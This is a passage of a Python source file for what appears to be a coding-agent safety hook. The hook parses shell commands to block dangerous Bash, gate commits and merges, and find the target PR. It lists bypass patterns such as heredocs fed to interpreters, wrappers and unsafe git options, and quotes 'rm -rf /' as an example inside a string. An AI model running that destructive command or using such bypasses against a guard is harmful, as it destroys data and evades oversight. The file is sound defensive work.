# receiver executes it: an interpreter (`bash <<EOF`) or a remote shell (`ssh host <<EOF`) is
# handed its PROGRAM that way, so those bodies stay in scope.
_HEREDOC_OPEN = re.compile(r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1")
_HEREDOC_EXECUTORS = frozenset(
    {"sh", "bash", "zsh", "ksh", "dash", "python", "python3", "perl", "ruby", "node"}
)


_OPENING_LINE_PUNCT = re.compile(r"[|;&()]")


def _body_is_executed(opening_line: str) -> bool:
    """True if whatever receives this heredoc will RUN its body (interpreter or remote shell).

    Decided on whole tokens, never on raw text: the remote-shell half used `_REMOTE_EXEC`'s
    `\\bssh\\b` over the opening line, so `cat > ssh-notes.md <<'EOF'` kept a documentation body
    in scope (2026-09 audit, A8). Every token position is tested, not only the command word, so a
    wrapper argument (`sudo -u deploy bash <<'EOF'`) cannot hide the executor — block-leaning,
    as the interpreter half always was."""
    flat = _OPENING_LINE_PUNCT.sub(" ", opening_line)
    words = _shell_tokens(flat)
    if words is None:  # unbalanced quotes: the plain word split
        words = flat.split()
    for i, word in enumerate(words):
        base = word.rsplit("/", 1)[-1]
        if base in _HEREDOC_EXECUTORS or _is_remote_exec(base, words[i + 1 :]):
            return True
    return False


def strip_heredoc_bodies(command: str) -> str:
    """Drop heredoc bodies that are data, keeping the ones that are programs.

    Pure and separately tested: it decides what the deny-list is allowed to look at, so it is the
    one place a false block (documentation) and a real bypass (`bash <<EOF`) are told apart."""
    lines = command.split("\n")
    kept: list[str] = []
    index = 0
    while index < len(lines):
        line = lines[index]
        kept.append(line)
        index += 1
        match = _HEREDOC_OPEN.search(line)
        if not match:
            continue
        delimiter = match.group(2)
        executed = _body_is_executed(line)
        while index < len(lines) and lines[index].strip() != delimiter:
            if executed:
                kept.append(lines[index])
            index += 1
        if index < len(lines):
            kept.append(lines[index])  # the terminator line itself
            index += 1
    return "\n".join(kept)


def classify_command(command: str) -> Decision:
    """Block (Decision.block) a clearly-dangerous Bash command; otherwise ALLOW.

    Conservative by design — a false block causes friction, so only unambiguous hazards match.
    Rules fire on the COMMAND WORD of a quote-aware segment (ADR 0054), so a command that merely
    quotes a dangerous-looking string (`git commit -m "block rm -rf /"`, a `python3 -c` script,
    a grep pattern) never blocks, while `sh -c` payloads and `$(…)`/backtick substitutions are
    followed recursively and unparseable segments degrade to the legacy text checks.

    Heredoc bodies are stripped first unless their receiver executes them
    (:func:`strip_heredoc_bodies`), so writing a document *about* a dangerous command does not
    trip the deny-list (ADR 0079).
    """
    return _classify(strip_heredoc_bodies(command), 0)


# --- test-gate: fast gate before commit/push ---------------------------------

# git commit/push in command position (not "echo 'git commit'"), tolerating an env-var prefix
# (`VAR=val git commit`) and git global flags (`git -c k=v commit`, `git -C dir commit`). This
# TEXT form is kept only for a segment `shlex` cannot tokenize; the primary check is on the command
# word of each quote-aware segment with heredoc bodies stripped (`_segment_commands`).
_COMMIT_PUSH = re.compile(
    r"(?:^|[\n;&|]\s*)(?:\w+=\S+\s+)*git\s+(?:-[cC]\s+\S+\s+|--\S+\s+|-\w\s+)*(?:commit|push)\b"
)


def _segment_commands(command: str) -> list[tuple[str, list[str], str]]:
    """``(command word, its arguments, segment text)`` for each quote-aware segment of
    ``command`` with heredoc bodies stripped; the command word is "" for a segment that does not
    tokenize, so a caller can fall back to a text match on that segment alone.

    The trigger checks (`is_commit_or_push`, `is_pr_merge`) used to run a raw regex over the whole
    command string that fired after any `;`/`|`/newline, so writing a README section that shows
    `git push` with a heredoc, or grepping for `'; git push'`, ran the commit gate — and while the
    gate happened to be failing, blocked the grep outright (2026-09 audit, A7). Same defect and
    same fix as the deny-list's ADR 0054/0079: a mention is not a command."""
    stripped = strip_heredoc_bodies(command)
    segments, balanced = _split_segments(stripped)
    if not balanced:
        segments = list(dict.fromkeys(segments + _segments(stripped)))
    result: list[tuple[str, list[str], str]] = []
    for segment in segments:
        tokens = _shell_tokens(segment)
        if tokens is None:
            result.append(("", [], segment))
            continue
        ci = _command_index(tokens)
        if ci is not None:
            result.append((tokens[ci].rsplit("/", 1)[-1], tokens[ci + 1 :], segment))
    return result


def is_commit_or_push(command: str) -> bool:
    """True for `git commit` / `git push` in command position — the test-gate trigger. An
    unparseable segment keeps the text match (block-leaning: the gate runs, which is the safe
    direction for a gate)."""
    for base, rest, segment in _segment_commands(command):
        if not base:
            if _COMMIT_PUSH.search(segment):
                return True
        elif base == "git" and _git_subcommand(rest)[0] in ("commit", "push"):
            return True
    return False


# --- pre-merge preflight: local state that will break the merge's local half (ADR 0076) ------
# `gh pr merge` merges on the SERVER and then tries to update the local checkout. Two local
# conditions make that second half fail, both hit while developing this plugin: another worktree
# already holds the base branch ("'master' is already used by worktree"), and a local base branch
# ahead of its upstream ("Not possible to fast-forward, aborting"). Neither loses work — the merge
# itself succeeded both times — so this WARNS and never blocks (see ADR 0076 for why).

# `gh` global flags may carry a separate argument (`gh --repo o/n pr merge`), so accept any
# leading tokens that are not the `pr` subcommand itself. Text form for unparseable segments only.
_PR_MERGE = re.compile(r"(?:^|[\n;&|]\s*)(?:\w+=\S+\s+)*gh\s+(?:(?!pr\b)\S+\s+)*pr\s+merge\b")


def _gh_merge_at(tokens: list[str], start: int) -> bool:
    """True if ``tokens[start]`` is `gh` (a leading `(` or `{` aside) and `pr merge` follows."""
    if tokens[start].lstrip("({").rsplit("/", 1)[-1] != "gh" or "pr" not in tokens[start + 1 :]:
        return False
    rest = tokens[start + 1 :]
    return rest[rest.index("pr") + 1 : rest.index("pr") + 2] == ["merge"]


def _wrapped_gh(tokens: list[str], first: int) -> int:
    """The index of a `gh pr merge`'s `gh` behind the wrapper or reserved word at ``first``, or -1.
    Walks past further prefixes, assignments, flags, a number (``timeout 5``) and one argument after
    a flag (``-C /x``, ``-u bob``); the first other word is the command, and if it is not `gh`,
    there is no merge (``then echo gh pr merge`` only prints)."""
    pending = False  # the previous word was a flag that may take this one as its argument
    for k in range(first + 1, len(tokens)):
        word = tokens[k]
        if _gh_merge_at(tokens, k):
            return k
        if word.rsplit("/", 1)[-1] in _MERGE_PREFIXES or _ENV_ASSIGN.match(word):
            pending = False
        elif word.startswith("-"):
            pending = "=" not in word
        elif pending or _NUMERICISH.match(word):
            pending = False
        else:
            return -1
    return -1


def is_pr_merge(command: str) -> bool:
    """True for `gh pr merge` in command position (not a quoted mention of it) — per quote-aware
    segment, heredoc bodies stripped, like :func:`is_commit_or_push`. Generous on purpose, as it
    only decides whether the merge gate looks: a backslash-newline is joined first (``gh pr``, a
    continuation, ``merge``), and behind a wrapper with arguments (``env -C /x``, ``sudo -D /x``,
    ``xargs``), a reserved word (``if``, ``then``, ``!``, ``{``, ``time``) or a ``(`` a `gh pr
    merge` still counts, so the gate can say it cannot judge it instead of saying nothing."""
    for base, rest, segment in _segment_commands(command.replace("\\\n", "")):
        if not base:
            if _PR_MERGE.search(segment):
                return True
            continue
        if _gh_merge_at([base, *rest], 0):
            return True
        tokens = _shell_tokens(segment) or [base]  # it tokenized: it has a command word
        first = next((k for k, t in enumerate(tokens) if not _ENV_ASSIGN.match(t)), 0)
        word = tokens[first].rsplit("/", 1)[-1]
        if word not in _MERGE_PREFIXES and word.lstrip("({") not in _MERGE_PREFIXES:
            continue
        if _wrapped_gh(tokens, first) >= 0:
            return True
    return False


@dataclass(frozen=True)
class MergeTarget:
    """Which PR one `gh pr merge` names, as `gh pr view` takes it (:func:`pr_merge_target`).

    ``selector`` is the number, URL or branch the command gave ("" = the PR of the branch checked
    out in ``cwd``), ``repo`` its ``-R``/``--repo`` (or a ``GH_REPO=`` prefix; "" = the repo of
    ``cwd``), ``cwd`` the directory the command runs it in, after any ``cd`` before it, and
    ``host`` a ``GH_HOST=`` prefix ("" = none). ``merges`` is False for a form that merges nothing
    (``--disable-auto``, ``--help``)."""

    selector: str
    repo: str
    cwd: str
    merges: bool = True
    host: str = ""


class UnattributableMerge(ValueError):
    """A `gh pr merge` the merge gate cannot pin to one PR as it will be when it merges; the
    message is the one-line reason, and the hook lets the merge through with it (fail open)."""


# `gh pr merge`'s flags (gh 2.x): shorthands, and which take a value. A flag outside both sets may
# take one, and its value would then read as the PR — so such a command is not attributed at all
# (gh refuses an unknown flag itself, so nothing merges unchecked on that account).
_MERGE_SHORT = {
    "-A": "--author-email", "-b": "--body", "-F": "--body-file", "-t": "--subject",
    "-R": "--repo", "-d": "--delete-branch", "-m": "--merge", "-r": "--rebase", "-s": "--squash",
    "-h": "--help",
}
_MERGE_VALUE_FLAGS = frozenset(
    {"--author-email", "--body", "--body-file", "--match-head-commit", "--subject", "--repo"}
)
_MERGE_BOOL_FLAGS = frozenset(
    {"--admin", "--auto", "--delete-branch", "--disable-auto", "--merge", "--rebase", "--squash",
     "--help"}
)
_BOOL_VALUES = {"true": True, "t": True, "1": True, "false": False, "f": False, "0": False}
# `-R`'s value, `[HOST/]OWNER/REPO`, and a `GH_HOST`. Both reach `gh`, so they are checked here.
_GH_REPO = re.compile(r"(?:[A-Za-z0-9][A-Za-z0-9.-]*/)?[A-Za-z0-9._-]+/[A-Za-z0-9._-]+")
_GH_HOST = re.compile(r"[A-Za-z0-9][A-Za-z0-9.-]{0,252}(?::[0-9]{1,5})?")
_MAX_SELECTOR = 512
# What a reason may quote from the command: a plain word, or nothing.
_QUOTABLE = re.compile(r"[A-Za-z0-9._:-]{1,40}")
# The GH_* a merge may be given: GH_REPO and GH_HOST are followed, and a credential is not needed,
# as the gate reads with the session's and a read it is refused fails open. Any other (such as
# GH_CONFIG_DIR) can change what `gh` resolves.
_GH_FOLLOWED = frozenset(
    {"GH_REPO", "GH_HOST", "GH_TOKEN", "GITHUB_TOKEN", "GH_ENTERPRISE_TOKEN",
     "GITHUB_ENTERPRISE_TOKEN"}
)
# What may be assigned for the merge itself: the above, and what only shapes `gh`'s output. Any
# other (GIT_DIR, GIT_WORK_TREE, GH_CONFIG_DIR, ...) can change which repo or PR `gh` resolves.
_MERGE_ENV_OK = _GH_FOLLOWED | {"GH_PROMPT_DISABLED", "GH_NO_UPDATE_NOTIFIER", "NO_COLOR",
                                "GH_PAGER", "PAGER"}
# Words that, before `gh`, mean the merge is wrapped: a reserved word of a compound command, or a
# command that runs the next one (perhaps elsewhere: `env -C`, `sudo -D`). The gate does not follow
# either, so it says so rather than judging a merge that may run in another directory, or not run.
_RESERVED = frozenset({"if", "then", "else", "elif", "do", "while", "until", "!", "{", "time"})
_MERGE_PREFIXES = _RESERVED | _WRAPPERS | {
    "xargs", "stdbuf", "setsid", "doas", "ionice", "chrt", "taskset", "unbuffer",
}
# What may run before the merge in the same command: it reads, and cannot change the PR, its
# checks or which PR the merge names. Anything else could (`gh pr ready`, `gh pr checks --watch`,
# a thread resolved through `gh api`, `gh pr checkout`, `git checkout`, `sleep`), so the gate,
# which reads the PR BEFORE the command runs, would judge a state the merge never sees.
_READ_ONLY_GIT = frozenset({"status", "log", "diff", "fetch", "rev-parse"})
_READ_ONLY_GH_PR = frozenset({"view", "status", "diff", "checks"})
_READ_ONLY_COMMANDS = frozenset({"echo", "true"})
# git's global flags an allowlisted git may carry: none of them changes the repo, config or program
# it runs (`-c`, `-C`, `--git-dir`, `--work-tree`, `--exec-path` all can).
_SAFE_GIT_GLOBALS = frozenset(
    {"--no-pager", "-P", "--no-optional-locks", "--literal-pathspecs", "--no-replace-objects"}
)
# Arguments that make an allowlisted git write a file or run a program.
# `--up` covers `--upload-pack` and every abbreviation `git fetch` accepts for it (`--upload=`).
_GIT_UNSAFE_ARGS = ("--output", "--ext-diff", "--up")


def _quoted(word: str) -> str:
    return f"`{word}`" if _QUOTABLE.fullmatch(word) else "a command"


@dataclass
class _Segment:
    """One simple command of a command line: its words (``dynamic`` marks a word holding a shell
    expansion), the control operators before and after it ("" at either end), and whether it
    redirects output to a file (anything but ``/dev/null`` or a descriptor)."""

    words: list[str]
    dynamic: list[bool]
    before: str
    after: str = ""
    writes: bool = False


def _redirection_end(text: str, i: int) -> int:
    """Where the redirection operator at ``text[i]`` ends: ``>``, ``>>``, ``>|``, ``>&``, ``&>``,
    ``&>>``, ``<``, ``<<``, ``<<-``, ``<<<``, ``<&``, ``<>``."""
    nxt = text[i + 1 : i + 2]
    if text[i] == "&":
        return i + 3 if text[i + 2 : i + 3] == ">" else i + 2
    if text[i] == ">":
        return i + 2 if nxt in (">", "|", "&") and nxt else i + 1
    if nxt == "<":
        return i + 3 if text[i + 2 : i + 3] in ("<", "-") and text[i + 2 : i + 3] else i + 2
    return i + 2 if nxt in ("&", ">") and nxt else i + 1


def _lex(command: str) -> tuple[list[_Segment], str]:
    """``command`` (heredoc bodies stripped) as shell words split into simple commands, with
    redirections and comments dropped and ``\\``-newline joined, the way a shell reads them.

    Lexing stops at a command substitution, a subshell or a group: what follows is not read, and
    the second element says why ("" when the whole line was read). The command it stopped in is
    left out, so a merge inside it or after it is not found. An unbalanced quote raises
    :class:`UnattributableMerge` — the shell would run nothing of it."""
    text = strip_heredoc_bodies(command)
    segments: list[_Segment] = []
    words: list[str] = []
    dynamic: list[bool] = []
    chars: list[str] = []
    state = {"started": False, "quoted": False, "dynamic": False, "writes": False}
    redirect = ""  # the redirection operator whose target the next word is
    before = ""

    def end_word() -> None:
        nonlocal redirect
        if state["started"]:
            if redirect:  # a redirection's target, not an argument
                if ">" in redirect and "".join(chars) != "/dev/null":
                    state["writes"] = True
                redirect = ""
            else:
                words.append("".join(chars))
                dynamic.append(state["dynamic"])
        chars.clear()
        state.update(started=False, quoted=False, dynamic=False)

    def end_segment(op: str) -> None:
        nonlocal words, dynamic, before, redirect
        end_word()
        redirect = ""
        if words:  # an empty one (a blank line, `&&` then a newline) changes nothing
            segments.append(_Segment(words, dynamic, before, op, bool(state["writes"])))
            words, dynamic, before = [], [], op
        state["writes"] = False

    i, n = 0, len(text)
    while i < n:
        ch = text[i]
        nxt = text[i + 1] if i + 1 < n else ""
        if ch == "\\":
            if nxt == "\n":
                i += 2  # a continuation line
                continue
            chars.append(nxt)
            state["started"] = True
            i += 2
            continue
        if ch == "'":
            end = text.find("'", i + 1)
            if end < 0:
                raise UnattributableMerge("an unbalanced quote")
            chars.append(text[i + 1 : end])
            state.update(started=True, quoted=True)
            i = end + 1
            continue
        if ch == '"':
            j = i + 1
            while True:
                if j >= n:
                    raise UnattributableMerge("an unbalanced quote")
                c = text[j]
                if c == '"':
                    break
                if c == "\\" and j + 1 < n and text[j + 1] in '$`"\\\n':
                    if text[j + 1] != "\n":
                        chars.append(text[j + 1])
                    j += 2
                    continue
                if c == "`" or (c == "$" and text[j + 1 : j + 2] == "("):
                    return segments, "a command substitution"
                if c == "$":
                    state["dynamic"] = True
                chars.append(c)
                j += 1
            state.update(started=True, quoted=True)
            i = j + 1
            continue
        if ch == "`" or (ch == "$" and nxt == "("):
            return segments, "a command substitution"
        if ch in "()":
            return segments, "a subshell"
        if ch == "$":
            state["dynamic"] = True
        if ch == "#" and not state["started"]:
            while i < n and text[i] != "\n":
                i += 1  # a comment, up to the newline
            continue
        if ch in "<>" or (ch == "&" and nxt == ">"):
            if state["started"] and not state["quoted"] and "".join(chars).isdigit():
                chars.clear()
                state["started"] = False  # `2>`: the descriptor is not an argument
            end_word()
            j = _redirection_end(text, i)
            op = text[i:j]
            if op.endswith("&") and j < n and text[j] == "-":
                j += 1  # `>&-`: closes a descriptor, no target word
            elif op.endswith("&") and j < n and text[j].isdigit():
                while j < n and text[j].isdigit():
                    j += 1  # `2>&1`: a descriptor, no target word
            else:
                redirect = op
            i = j
            continue
        if ch in ";|&\n":
            op = ch
            if ch in "&|" and nxt == ch:
                op = ch * 2
            elif ch == "|" and nxt == "&":
                op = "|&"
            end_segment(op)
            i += len(op)
            continue
        if ch in " \t":
            end_word()
            i += 1
            continue
        chars.append(ch)
        state["started"] = True
        i += 1
    end_segment("")
    return segments, ""


def _merge_flags(args: list[str]) -> tuple[dict[str, str], list[str]]:
    """``gh pr merge``'s arguments as ``({long flag: value}, positionals)``, read the way gh's flag
    parser reads them (``--f v``, ``--f=v``, ``-fv``, combined ``-ds``, ``--squash=false``, ``--``
    ends the flags; a shorthand is stored under its long name, so the LAST ``-R``/``--repo``
    wins, as in gh). A set bool flag maps to "". Raises :class:`UnattributableMerge`."""
    flags: dict[str, str] = {}
    positionals: list[str] = []
    i = 0
    while i < len(args):
        token = args[i]
        i += 1
        if token == "--":
            positionals.extend(args[i:])
            break
        if token.startswith("--"):
            name, eq, value = token.partition("=")
            if name in _MERGE_BOOL_FLAGS:
                if eq and value.lower() not in _BOOL_VALUES:
                    raise UnattributableMerge(f"{_quoted(name)} is given a non-bool value")
                if not eq or _BOOL_VALUES[value.lower()]:
                    flags[name] = ""
                else:
                    flags.pop(name, None)
            elif name in _MERGE_VALUE_FLAGS:
                if not eq:
                    if i >= len(args):
                        raise UnattributableMerge(f"{_quoted(name)} has no value")
                    value, i = args[i], i + 1
                flags[name] = value
            else:
                raise UnattributableMerge(f"`gh pr merge` has no flag {_quoted(name)}")
        elif token.startswith("-") and len(token) > 1:
            j = 1
            while j < len(token):
                name = _MERGE_SHORT.get("-" + token[j], "")
                j += 1
                if name in _MERGE_BOOL_FLAGS:
                    flags[name] = ""
                    continue
                if name not in _MERGE_VALUE_FLAGS:
                    raise UnattributableMerge(f"`gh pr merge` has no flag {_quoted(token[:j])}")
                value = token[j:]
                value = value[1:] if value.startswith("=") else value
                if not value:
                    if i >= len(args):
                        raise UnattributableMerge(f"{_quoted(name)} has no value")
                    value, i = args[i], i + 1
                flags[name] = value
                break
        else:
            positionals.append(token)
    return flags, positionals


def _cd_target(directory: str, args: list[str], dynamic: list[bool]) -> str:
    """The directory after ``cd <args>`` from ``directory``. Raises when it cannot be told without
    a shell (no argument, ``-``, an expansion, a glob)."""
    if len(args) != 1 or any(dynamic) or args[0] in ("", "-") or any(c in args[0] for c in "*?[{"):
        raise UnattributableMerge("a `cd` whose target only a shell can work out")
    return os.path.normpath(os.path.join(directory, os.path.expanduser(args[0])))


def _cd_takes_effect(segments: list[_Segment], index: int, merge: int) -> bool:
    """Whether the ``cd`` at ``index`` has surely changed directory by the time the merge at
    ``merge`` runs: not in a pipeline or the background, and either run unconditionally or chained
    to the merge by ``&&`` alone (so the merge runs only if it did)."""
    cd = segments[index]
    if cd.after in ("|", "|&", "&", "||") or cd.before in ("|", "|&", "||"):
        return False
    if cd.before in ("", ";", "\n", "&"):
        return True
    return all(segments[k].after == "&&" for k in range(index, merge))


def _read_only_git(rest: list[str]) -> bool:
    """Whether ``git <rest>`` is an allowlisted read: only safe globals before the subcommand, and
    no argument that writes a file or runs a program."""
    k = 0
    while k < len(rest) and rest[k].startswith("-"):
        if rest[k] not in _SAFE_GIT_GLOBALS:
            return False
        k += 1
    if k >= len(rest) or rest[k] not in _READ_ONLY_GIT:
        return False
    return not any(w.startswith(_GIT_UNSAFE_ARGS) for w in rest[k + 1 :])


def _not_read_only(segment: _Segment) -> str:
    """Why a command before the merge may change the PR, its checks or which PR the merge names
    ("" when it only reads, see ``_READ_ONLY_*``). A plain command word is required: a wrapper or
    an assignment before it (``GIT_EXTERNAL_DIFF=…``) can make a read run something else."""
    words = segment.words
    ci = _command_index(words)
    label = _label(words)
    changes = (
        f"{label} runs before the merge in the same command, and may change the PR or which PR "
        "it is"
    )
    if ci is None:  # only assignments: shell variables, harmless unless they steer gh or git
        # HOME and XDG_* redirect gh's config and stored logins just as GH_* does
        steers = ("GH_", "GITHUB_", "GIT_", "HOME=", "XDG_")
        return changes if any(w.startswith(steers) for w in words) else ""
    if segment.writes:
        return f"{label} writes to a file before the merge in the same command"
    if ci != 0:
        if _ENV_ASSIGN.match(words[0]):
            return f"a variable set for {label} before the merge may change what it does"
        return f"{_quoted(words[0].rsplit('/', 1)[-1])} wraps a command before the merge"
    base, rest = words[0].rsplit("/", 1)[-1], words[1:]
    if base in _READ_ONLY_COMMANDS:
        return ""
    if base == "git":
        if _read_only_git(rest):
            return ""
        flags = list(itertools.takewhile(lambda w: w.startswith("-"), rest))
        if any(w not in _SAFE_GIT_GLOBALS for w in flags) or any(
            w.startswith(_GIT_UNSAFE_ARGS) for w in rest
        ):
            return (
                "a `git` option before the merge that the gate does not allow (it can write a "
                "file, run a program or read another repo)"
            )
    if base == "gh" and rest[:1] == ["pr"] and rest[1:2] and rest[1] in _READ_ONLY_GH_PR:
        if not (rest[1] == "checks" and any(w.startswith("--watch") for w in rest)):
            return ""
    return changes


def _label(words: list[str]) -> str:
    """How a reason names a command from the line: its command word, plus a gh/git subcommand."""
    ci = _command_index(words)
    if ci is None:
        return "a variable assignment"
    base, rest = words[ci].rsplit("/", 1)[-1], words[ci + 1 :]
    shown = [base] + (rest[:2] if base == "gh" else rest[:1] if base == "git" else [])
    if not all(_QUOTABLE.fullmatch(w) for w in shown):
        return "a command"
    return f"`{' '.join(shown)}`"


def _merge_gh_index(words: list[str]) -> int:
    """The index of the `gh` of a `gh pr merge` in ``words``, or -1: in command position after
    assignments, or behind a wrapper or reserved word (which :func:`pr_merge_target` refuses)."""
    first = next((k for k, w in enumerate(words) if not _ENV_ASSIGN.match(w)), None)
    if first is None:
        return -1
    if _gh_merge_at(words, first):
        return first
    if words[first].rsplit("/", 1)[-1] in _MERGE_PREFIXES:
        return _wrapped_gh(words, first)
    return -1


def pr_merge_target(command: str, cwd: str) -> MergeTarget | None:
    """The one PR ``command``'s `gh pr merge` names, run from ``cwd``, as it reads before the
    command runs. None when no `gh pr merge` is in command position (in a line read to its end:
    one cut short by a substitution or subshell raises, as the merge may be in what was not read).

    Raises :class:`UnattributableMerge` with the reason when that PR or its state cannot be told
    from the command alone: two merges; an unbalanced quote; a command substitution, subshell or
    group before or around the merge; anything before the merge that is not read-only (see
    ``_READ_ONLY_*``), since it could change the PR, its checks, or which PR is meant; a ``cd`` that
    may not take effect or whose target needs a shell; a shell expansion in the merge; a flag `gh
    pr merge` does not have; more than one PR argument; a ``-R`` or ``GH_HOST`` that is not one; a
    ``GH_*`` the gate does not follow. Redirections and comments are dropped as the shell drops
    them. Pure, apart from ``~`` in a ``cd``."""
    segments, stopped = _lex(command)
    merges = [k for k, segment in enumerate(segments) if _merge_gh_index(segment.words) >= 0]
    if not merges:
        if stopped:
            raise UnattributableMerge(f"{stopped} before or around the merge")
        return None
    if len(merges) > 1:
        raise UnattributableMerge("two merges in one command")
    m = merges[0]
    directory = cwd
    for k in range(m):
        words = segments[k].words
        ci = _command_index(words)
        if ci is not None and words[ci].rsplit("/", 1)[-1] in ("cd", "pushd"):
            if not _cd_takes_effect(segments, k, m):
                raise UnattributableMerge("a `cd` that may not take effect before the merge")
            directory = _cd_target(directory, words[ci + 1 :], segments[k].dynamic[ci + 1 :])
        else:
            reason = _not_read_only(segments[k])
            if reason:
                raise UnattributableMerge(reason)
    words, dynamic = segments[m].words, segments[m].dynamic
    if any(dynamic):
        raise UnattributableMerge("a shell expansion in the merge")
    g = _merge_gh_index(words)
    wrapper = next((w for w in words[:g] if not _ENV_ASSIGN.match(w)), None)
    if wrapper is not None:
        name = wrapper.rsplit("/", 1)[-1]
        if name in _RESERVED:
            raise UnattributableMerge("a compound command around the merge (`if`, `{`, `!`, ...)")
        raise UnattributableMerge(f"{_quoted(name)} wraps the merge, which may run it elsewhere")
    rest = words[g + 1 :]
    p = rest.index("pr")
    flags, positionals = _merge_flags([*rest[:p], *rest[p + 2 :]])
    env = {w.partition("=")[0]: w.partition("=")[2] for w in words[:g]}
    for name in env:
        if name not in _MERGE_ENV_OK:
            raise UnattributableMerge(f"{_quoted(name)} is set for the merge")
    host = env.get("GH_HOST", "")
    if "GH_HOST" in env and not _GH_HOST.fullmatch(host):
        raise UnattributableMerge("`GH_HOST` is not a host name")
    if len(positionals) > 1:
        raise UnattributableMerge("more than one PR argument")
    selector = positionals[0] if positionals else ""
    if selector.startswith("-") or len(selector) > _MAX_SELECTOR or "\n" in selector:
        raise UnattributableMerge("a PR argument the gate does not pass on")
    repo = flags.get("--repo", env.get("GH_REPO", ""))
    if repo and not _GH_REPO.fullmatch(repo):
        raise UnattributableMerge("a repo that is not [HOST/]OWNER/REPO")
    merges_pr = not ({"--disable-auto", "--help"} & set(flags))
    return MergeTarget(selector, repo, directory, merges_pr, host)


def _host_name(netloc: str) -> str:
    """``netloc`` without user info or port, lower-cased; a bracketed IPv6 literal keeps its
    brackets whole (cutting at its first ``:`` would make every address with that prefix match)."""
    host = netloc.rpartition("@")[2]
    if host.startswith("["):
        return host.partition("]")[0].lower() + "]" if "]" in host else _NO_HOST
    return host.partition(":")[0].lower()


# A host no allowlist holds: what a URL-shaped value with no readable host stands for, so the gate
# refuses to ask about it rather than treating it as "names no host".
_NO_HOST = "invalid.invalid"
NO_HOST = _NO_HOST  # public: the merge gate never allows it
_SCP_LIKE = re.compile(r"\A[^/:@]*@[^/:]+:")


def _named_host(value: str) -> str | None:
    """The host a URL-shaped ``value`` names, or None when it is not URL-shaped. gh parses a
    selector or ``-R`` value as a URL when it has a scheme (Go lower-cases it, so ``HTTPS://``) and
    ``-R`` also takes ``git@host:owner/repo``; a URL with no readable host is :data:`_NO_HOST`."""
    if "://" in value:
        return _host_name(value.split("://", 1)[1].split("/", 1)[0]) or _NO_HOST
    if _SCP_LIKE.match(value):
        return remote_host(value) or _NO_HOST
    return None


def merge_hosts(target: MergeTarget) -> list[str]:
    """EVERY host the command's own words could send gh to: a URL selector's, ``-R``'s (URL,
    ``git@host:`` or ``HOST/OWNER/REPO``) and ``GH_HOST``. gh uses a selector's host only when it
    is a PR URL and otherwise falls back to ``-R``, ``GH_HOST`` or the remotes, so the gate must
    allow all of them, not the first one found. Without ``-R`` the remotes of the directory the
    merge runs in are candidates too; the caller reads those."""
    hosts = []
    for value in (target.selector, target.repo):
        named = _named_host(value)
        if named is not None:
            hosts.append(named)
    parts = target.repo.split("/")
    if len(parts) == 3 and _named_host(target.repo) is None:
        hosts.append(_host_name(parts[0]))
    if target.host:
        hosts.append(_host_name(target.host) or _NO_HOST)
    return hosts


def merge_host(target: MergeTarget) -> str:
    """The host a merge directs `gh` to, by the command's own words: a URL's (any scheme case), else
    ``-R``'s URL, ``git@host:`` or ``HOST/OWNER/REPO``, else ``GH_HOST``; "" when it names none (gh
    then uses the checkout's)."""
    for value in (target.selector, target.repo):
        named = _named_host(value)
        if named is not None:
            return named
    parts = target.repo.split("/")
    if len(parts) == 3:
        return _host_name(parts[0])
    return _host_name(target.host)


def remote_host(url: str) -> str:
    """The host of a git remote URL (``scheme://[user@]host[:port]/...`` or ``[user@]host:path``);
    "" for a local path."""
    if "://" in url:
        return _host_name(url.split("://", 1)[1].split("/", 1)[0])
    head = url.split("/", 1)[0]
    if ":" in head:
        return _host_name(head.partition(":")[0])
    return ""


def worktree_branches(porcelain: str) -> dict[str, str]:
    """Parse `git worktree list --porcelain` into ``{worktree path: branch}``.

    Pure so the parsing is testable without a git repo; detached worktrees are omitted (they hold
    no branch and so cannot collide)."""
    result: dict[str, str] = {}
    path = ""
    for line in porcelain.splitlines():
        if line.startswith("worktree "):
            path = line[len("worktree ") :].strip()
        elif line.startswith("branch ") and path:
            result[path] = line[len("branch ") :].strip().removeprefix("refs/heads/")
    return result


def merge_preflight(
    base: str, worktrees: dict[str, str], ahead: int, *, main_root: str
) -> Decision:
    """Warn about local state that will break the local half of `gh pr merge`. Never blocks.

    ``worktrees`` is :func:`worktree_branches`' output, ``main_root`` the main checkout (which is
    *allowed* to hold ``base`` — that is the normal case), ``ahead`` how many commits local ``base``
    has that its upstream does not."""
    problems = []
    holders = [p for p, branch in worktrees.items() if branch == base and p != main_root]
    if holders:
        problems.append(
            f"a worktree holds '{base}' ({', '.join(sorted(holders))}) — `gh` cannot check it out; "
            f"`git worktree remove` it first"
        )
    if ahead > 0:
        problems.append(
            f"local '{base}' is ahead of its upstream by {ahead} — `gh` will fail to fast-forward "
            f"your checkout after the merge; `git fetch` and reconcile (the merge itself still "
            f"succeeds on the server)"
        )
    if not problems:
        return ALLOW
    return Decision(False, "pre-merge: " + "; ".join(problems))


# --- test-gate: the directory a commit or push acts on (ADR 0111) ------------------------------
# The hook payload's `cwd` is the shell's directory when the Bash call STARTS. `cd .. && git commit`
# and `git -C <root> commit` commit somewhere else, and the gate used to run (and read its settings)
# in the start directory: a subdirectory's linter blocked a root commit it had nothing to do with.
# :func:`commit_dir` follows those forms and nothing else: an ALLOWLIST of the whole line, since a
# denylist of what may move a shell missed `{ }`, `!`, `if`, `env --chdir=` and `export GIT_DIR`.
# The gate runs project scripts in what it returns before the user is asked, so it only ever moves
# to a directory that is tracked, not ignored, in the start directory's own work tree.

# A balanced `-m "$(cat <<'EOF' … EOF\n)"` message, the form agents commit with, read as one opaque
# word: quoted delimiter (no expansion in the body), and the first line starting with the delimiter
# must be exactly it, followed by `)"` (bash also closes on a line like `EOF)`; that shape is
# refused). The same shape `gate_scope._HEREDOC_MESSAGES` accepts, anywhere in the line.
_HEREDOC_WORD = re.compile(r"""("\$\(cat <<'(\w+)'\n(?:(?!\2)[^\n]*\n)*\2\n\)")""")
_BLANKS = re.compile(r"[ \t]+")
_GIT_FOLLOWED = frozenset({"add", "commit", "push"})  # what a followed line's git may run
_COMMIT_DIR_BUDGET = 2.0  # seconds for all four git reads (the hook is capped at 120)


def _plain_segments(command: str) -> list[list[str | None]] | None:
    """``command`` as ``&&``-joined segments of words, or None unless every character is one of: a
    word of safe characters and plain quotes (``gate_scope._WORD``: no expansion, glob, tilde,
    brace or backslash, and a newline only inside quotes), a balanced heredoc message (None stands
    for it), blanks, ``&&``.
    No other separator, redirection, comment, subshell or group can then be in the line."""
    from agentic_forge import gate_scope

    word = re.compile(gate_scope._WORD)
    text = command.strip(" \t\n")
